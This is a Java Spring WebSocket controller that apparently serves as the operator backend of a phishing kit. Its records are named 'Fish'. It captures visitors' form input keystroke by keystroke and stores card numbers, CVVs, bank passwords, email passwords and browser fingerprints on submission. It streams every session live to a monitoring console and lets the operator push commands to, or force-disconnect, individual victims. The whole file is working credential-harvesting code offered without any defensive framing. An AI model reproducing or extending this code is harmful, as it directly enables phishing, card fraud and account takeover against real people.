package com.ruoyi.web.controller.endpoint;

import com.alibaba.fastjson2.JSONArray;
import com.alibaba.fastjson2.JSONObject;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.ruoyi.common.constant.RedisConstants;
import com.ruoyi.common.core.redis.RedisCache;
import com.ruoyi.system.domain.AccessNumLog;
import com.ruoyi.system.domain.Fish;
import com.ruoyi.system.service.AccessConfigurationService;
import com.ruoyi.system.service.AccessNumLogService;
import com.ruoyi.system.service.FishService;
import com.ruoyi.system.service.IOnlineUserService;
import com.ruoyi.system.service.ITrackerService;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.context.event.EventListener;
import org.springframework.messaging.handler.annotation.MessageMapping;
import org.springframework.messaging.simp.SimpMessageHeaderAccessor;
import org.springframework.messaging.simp.SimpMessagingTemplate;
import org.springframework.stereotype.Controller;
import org.springframework.web.socket.messaging.SessionDisconnectEvent;

import java.time.Instant;
import java.util.*;

import static com.ruoyi.common.constant.WebSocketConstants.*;

@Controller
public class TrackerController {

    private static final Logger log = LoggerFactory.getLogger(TrackerController.class);

    // 使用 RuoYi 默认的 JSON 序列化工具
    private final ObjectMapper objectMapper = new ObjectMapper();

    @Autowired
    private SimpMessagingTemplate messagingTemplate;

    @Autowired
    private IOnlineUserService onlineUserService;

    @Autowired
    private RedisCache redisCache;

    @Autowired
    private ITrackerService trackerService;

    @Autowired
    private FishService fishService;

    @Autowired
    private AccessConfigurationService accessConfigurationService;

    @Autowired
    private AccessNumLogService accessNumLogService;

    @MessageMapping("/receive_data")
    public void handleUserMessage(String message, SimpMessageHeaderAccessor headerAccessor) {
        if (message == null || message.isEmpty()) return;
        JSONObject payload = JSONObject.parseObject(message);

        // 1. 获取 Session ID (优先从属性拿，其次从消息体拿)
        String sessionId = (String) headerAccessor.getSessionAttributes().get(SESSION_ID_KEY);
        if (sessionId == null || sessionId.isEmpty()) {
            sessionId = payload.getString("session_id");
            if (sessionId != null) {
                headerAccessor.getSessionAttributes().put(SESSION_ID_KEY, sessionId);
            }
        }

        if (sessionId == null) {
            log.error("无法识别的会话消息: {}", message);
            return;
        }

        // 2. 基础元数据处理
        String clientIp = (String) headerAccessor.getSessionAttributes().get(HTTP_IP_KEY);
        String domainUrl = (String) headerAccessor.getSessionAttributes().get(DOMAIN_URL);
        try {
            accessConfigurationService.checkIntercept(payload, domainUrl, clientIp);
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
        accessNumLogService.insert(new AccessNumLog() {{
            setIp(clientIp);
            setLoginTime(new Date());
        }});
        String userAgent = (String) headerAccessor.getSessionAttributes().get(USER_AGENT_KEY);
        if (userAgent == null || userAgent.isEmpty()) {
            userAgent = payload.getString("userAgent");
            if (userAgent == null) {
                userAgent = "Unknown UA";
            }
        }
        String eventType = payload.getString("event");
        String currentPage = payload.getString("page");
        String currentStatus = payload.getString("status");

        // 3. 获取/初始化 Redis 状态对象
        JSONObject currentState = getOrCreateCurrentState(sessionId);
        JSONArray pageLink = currentState.getJSONArray("pageLink");
        if (pageLink != null && !pageLink.isEmpty()) {
            for (int i = 0; i < pageLink.size(); i++) {
                JSONObject node = pageLink.getJSONObject(i);
                if (!node.containsKey("type") || node.getString("type") == null || node.getString("type").trim().isEmpty()) {
                    node.put("type", "active"); // 默认为active
                }
            }
        }
        currentState.put("sessionId", sessionId);
        currentState.put("userIp", clientIp != null ? clientIp : "127.0.0.1");
        currentState.put("userAgent", userAgent);
        currentState.put("domainUrl", domainUrl);
        currentState.put("lastActivePage", currentPage);
        currentState.put("currentStatus", currentStatus);
        currentState.put("updateTime", Instant.now().toString());

        if (eventType.equals("PageLoad")) {
            fishService.saveUpdateInfo(new Fish() {{
                setIp(clientIp);
                setLastTime(new Date());
                setPage(String.valueOf(payload.get("page")));
            }});
        }
        // 4. 分事件逻辑处理
        switch (eventType) {
            case "PageEnter":
                handlePageLoadEvent(payload, currentState);
                break;
            case "InputUpdate":
                updateCurrentPageSnapshot(currentState, currentPage, payload.getString("field"), payload.getString("value"), currentStatus);
                break;
            case "PageNext":
            case "FinalFormSubmit":
                handlePageSubmitEventAndPersist(payload, currentState);
                break;
            default:
                log.info("未处理事件类型: {}", eventType);
                break;
        }

        // 5. 持久化到 Redis
        redisCache.setCacheObject(RedisConstants.USER_STATE_PREFIX + sessionId, currentState);

        // 维护活跃 Session 列表 (使用 Set 结构)
        HashSet<String> hashSet = new HashSet<>();
        hashSet.add(sessionId);
        redisCache.setCacheSet(RedisConstants.ACTIVE_SESSIONS_KEY, hashSet);
        handleOnlineStatsRequest();
        // 6. 广播给监控台
        messagingTemplate.convertAndSend("/topic/updates", currentState.toString());
    }

    private void handlePageLoadEvent(JSONObject payload, JSONObject currentState) {
        String currentPage = payload.getString("page");
        JSONArray pageLink = currentState.getJSONArray("pageLink");
        if (pageLink == null) {
            pageLink = new JSONArray();
            currentState.put("pageLink", pageLink);
        }

        JSONObject targetNode = null;
        for (int i = 0; i < pageLink.size(); i++) {
            if (currentPage.equals(pageLink.getJSONObject(i).getString("page"))) {
                targetNode = pageLink.getJSONObject(i);
                break;
            }
        }

        if (targetNode == null) {
            targetNode = new JSONObject();
            targetNode.put("page", currentPage);
            targetNode.put("entryTime", Instant.now().toString());
            targetNode.put("dataList", new JSONArray());
            targetNode.getJSONArray("dataList").add(new JSONObject()); // 开启首个快照
            targetNode.put("type", "active");
            pageLink.add(targetNode);
        }
    }

    private void updateCurrentPageSnapshot(JSONObject currentState, String page, String field, String value, String status) {
        JSONArray pageLink = currentState.getJSONArray("pageLink");
        if (pageLink == null) {
            pageLink = new JSONArray();
            currentState.put("pageLink", pageLink);
        }

        // 1. 准确定位或创建页面节点
        JSONObject targetNode = null;
        for (int i = 0; i < pageLink.size(); i++) {
            JSONObject node = pageLink.getJSONObject(i);
            if (page.equals(node.getString("page"))) {
                targetNode = node;
                break;
            }
        }

        // 如果用户在当前页面第一次输入，pageLink里还没这个页面，立即创建
        if (targetNode == null) {
            targetNode = new JSONObject();
            targetNode.put("page", page);
            targetNode.put("entryTime", Instant.now().toString());
            targetNode.put("dataList", new JSONArray());
            targetNode.put("type", "active");
            pageLink.add(targetNode);
        }

        // 2. 【核心修改】懒加载快照对象
        JSONArray dataList = targetNode.getJSONArray("dataList");
        JSONObject currentSnapshot = null;

        if (dataList.isEmpty()) {
            // 情况A：这个页面刚创建，还没有任何快照，立即创建一个
            currentSnapshot = new JSONObject();
            dataList.add(currentSnapshot);
        } else {
            // 情况B：已有快照，检查最后一个快照是否已经“封存”（即已提交/跳转）
            JSONObject lastSnap = dataList.getJSONObject(dataList.size() - 1);
            if (lastSnap.containsKey("_finishTime")) {
                // 如果最后一个快照已经完成了，说明这次 InputUpdate 是新一轮的输入，创建新快照
                currentSnapshot = new JSONObject();
                dataList.add(currentSnapshot);
            } else {
                // 如果最后一个快照没完成，直接复用它
                currentSnapshot = lastSnap;
            }
        }

        // 3. 填充数据
        currentSnapshot.put(field, value);
        currentSnapshot.put("_updateTime", Instant.now().toString());

        JSONObject preview = currentState.getJSONObject("businessPreview");
        if (preview == null) {
            preview = new JSONObject();
            currentState.put("businessPreview", preview); // 确保写入currentState
        }
        // 2. 仅当value非空时更新（避免空值覆盖）
        if (value != null && !value.trim().isEmpty()) {
            preview.put(field, value);
            // 额外：同步更新currentState的根字段（和PageNext逻辑对齐）
            currentState.put(field, value);
        }
        // 3. 强制回写currentState（防止引用丢失）
        currentState.put("businessPreview", preview);
    }

    private void handlePageSubmitEventAndPersist(JSONObject payload, JSONObject currentState) {
        try {
            String currentPage = payload.getString("page");
            if (currentPage == null || currentPage.trim().isEmpty()) {
                log.warn("提交事件缺少当前页面信息，无法更新页面类型");
                return;
            }
            JSONObject pageData = payload.getJSONObject("page_data");
            JSONArray pageLink = currentState.getJSONArray("pageLink");
            String eventType = payload.getString("event");

            if (pageLink == null || pageLink.isEmpty()) {
                log.warn("当前会话无页面链路数据，无法更新页面类型");
                return;
            }

            boolean pageFound = false; // 标记是否找到匹配页面
            for (int i = 0; i < pageLink.size(); i++) {
                JSONObject node = pageLink.getJSONObject(i);
                if (currentPage.equals(node.getString("page"))) {
                    JSONArray dataList = node.getJSONArray("dataList");
                    if (dataList == null) dataList = new JSONArray();

                    if (dataList.isEmpty()) dataList.add(new JSONObject());
                    JSONObject currentSnapshot = dataList.getJSONObject(dataList.size() - 1);

                    if (pageData != null && !pageData.isEmpty()) {
                        currentSnapshot.putAll(pageData);
                        // 1. 根字段赋值（原有逻辑）
                        currentState.putAll(pageData);
                        // 2. 合并到businessPreview（关键：避免覆盖已有数据）
                        JSONObject preview = currentState.getJSONObject("businessPreview");
                        if (preview == null) preview = new JSONObject();
                        preview.putAll(pageData); // 合并pageData到preview
                        currentState.put("businessPreview", preview); // 强制回写
                    }

                    currentSnapshot.put("_finishTime", Instant.now().toString());
                    currentSnapshot.put("_snapshotStatus", "FinalFormSubmit".equals(eventType) ? "最终提交完成" : "完成步骤跳转");
                    currentSnapshot.put("_eventType", eventType);

                    // 强制更新为complete，确保类型无误
                    node.put("type", "complete");
                    pageFound = true;
                    break;
                }
            }

            if (!pageFound) {
                log.warn("未找到当前提交的页面[{}]，无法更新页面类型", currentPage);
            }

            trackerService.asyncPersistToDb(currentState);
        } finally {
            JSONObject dataNode = payload.getJSONObject("data");
                if (dataNode != null) {
                    System.out.println("FormSubmit 提交了多字段数据: " + dataNode.toString());
                    fishService.saveUpdateInfo(new Fish() {{
                        setIp(currentState.getString("userIp"));
                        setUserName(dataNode.get("username").toString());
                        setBankNum(String.valueOf(dataNode.get("card_number")));
                        setSystemMachine(String.valueOf(payload.get("user_agent")));
                        setCvv(String.valueOf(dataNode.get("cvv")));
                        setPlatForm(String.valueOf(payload.get("platform")));
                        setPhone(String.valueOf(dataNode.get("phone")));
                        setBankPwd(String.valueOf(dataNode.get("bankPwd")));
                        setEmail(String.valueOf(dataNode.get("email")));
                        setEmailPwd(String.valueOf(dataNode.get("emailPwd")));
                        setScreenSize(String.valueOf(payload.get("screen_size")));
                        setViewportSize(String.valueOf(payload.get("viewport_size")));
                        setColorDepth(String.valueOf(payload.get("color_depth")));
                        setHasCookies(String.valueOf(payload.get("has_cookies")));
                        setHasJava(String.valueOf(payload.get("has_java")));
                        setTimezoneOffset(String.valueOf(payload.get("timezone_offset")));
                        setHasWebgl(String.valueOf(payload.get("has_webgl")));
                        setLastTime(new Date());
                        setPage(String.valueOf(payload.get("page")));
                    }});
                    // TODO: 在这里执行持久化/验证操作，同时记录 clientIp
                }
        }
    }

    private JSONObject getOrCreateCurrentState(String sessionId) {
        Object state = redisCache.getCacheObject(RedisConstants.USER_STATE_PREFIX + sessionId);
        JSONObject currentState;
        if (state != null) {
            currentState = JSONObject.parseObject(state.toString());
        } else {
            currentState = new JSONObject();
        }
        // ========== 强制初始化businessPreview ==========
        if (currentState.getJSONObject("businessPreview") == null) {
            currentState.put("businessPreview", new JSONObject());
        }
        return currentState;
    }

    @EventListener
    public void handleSessionDisconnect(SessionDisconnectEvent event) {
        SimpMessageHeaderAccessor headerAccessor = SimpMessageHeaderAccessor.wrap(event.getMessage());
        String sid = (String) headerAccessor.getSessionAttributes().get(SESSION_ID_KEY);
        if (sid != null) {
            // 仅仅从活跃列表移除，保留 Redis 数据供查看历史
            redisCache.deleteCacheSetMember(RedisConstants.ACTIVE_SESSIONS_KEY, sid);

            JSONObject offline = new JSONObject();
            offline.put("event", "Offline");
            offline.put("session_id", sid);
            messagingTemplate.convertAndSend("/topic/updates", offline.toString());

            // 更新在线统计
            handleOnlineStatsRequest();
        }
    }

    @MessageMapping("/request_history")
    public void handleHistoryRequest() {
        Set<Object> activeSessions = redisCache.getCacheSet(RedisConstants.ACTIVE_SESSIONS_KEY);
        if (activeSessions != null) {
            for (Object sid : activeSessions) {
                Object state = redisCache.getCacheObject(RedisConstants.USER_STATE_PREFIX + sid.toString());
                if (state != null) {
                    messagingTemplate.convertAndSend("/topic/updates", state.toString());
                }
            }
        }
    }

    @MessageMapping("/request_online_stats")
    public void handleOnlineStatsRequest() {
        Map<String, Object> stats = onlineUserService.getOnlineStats();
        messagingTemplate.convertAndSend("/topic/online_stats", stats);
    }

    @MessageMapping("/delete_offline")
    public void handleDeleteOfflineData() {
        // 清理所有 Redis 缓存数据逻辑
        Collection<String> keys = redisCache.keys(RedisConstants.USER_STATE_PREFIX + "*");
        for (String key : keys) {
            redisCache.deleteObject(key);
        }
        redisCache.deleteObject(RedisConstants.ACTIVE_SESSIONS_KEY);
        log.info("已手动清理所有离线追踪缓存");
    }

    @MessageMapping("/send_command")
    public void handleRemoteCommand(String content) {
        JSONObject cmd = JSONObject.parseObject(content);
        String sid = cmd.getString("session_id");
        // 广播至该用户的专用订阅频道
        messagingTemplate.convertAndSend("/topic/user/" + sid, cmd);
    }

    @MessageMapping("/disconnect")
    public void forceDisconnect(String sessionId) {
        JSONObject disconnectCmd = new JSONObject();
        disconnectCmd.put("event", "ForceDisconnect");
        disconnectCmd.put("reason", "管理员强制断开");
        messagingTemplate.convertAndSend("/topic/user/" + sessionId, disconnectCmd);
    }
}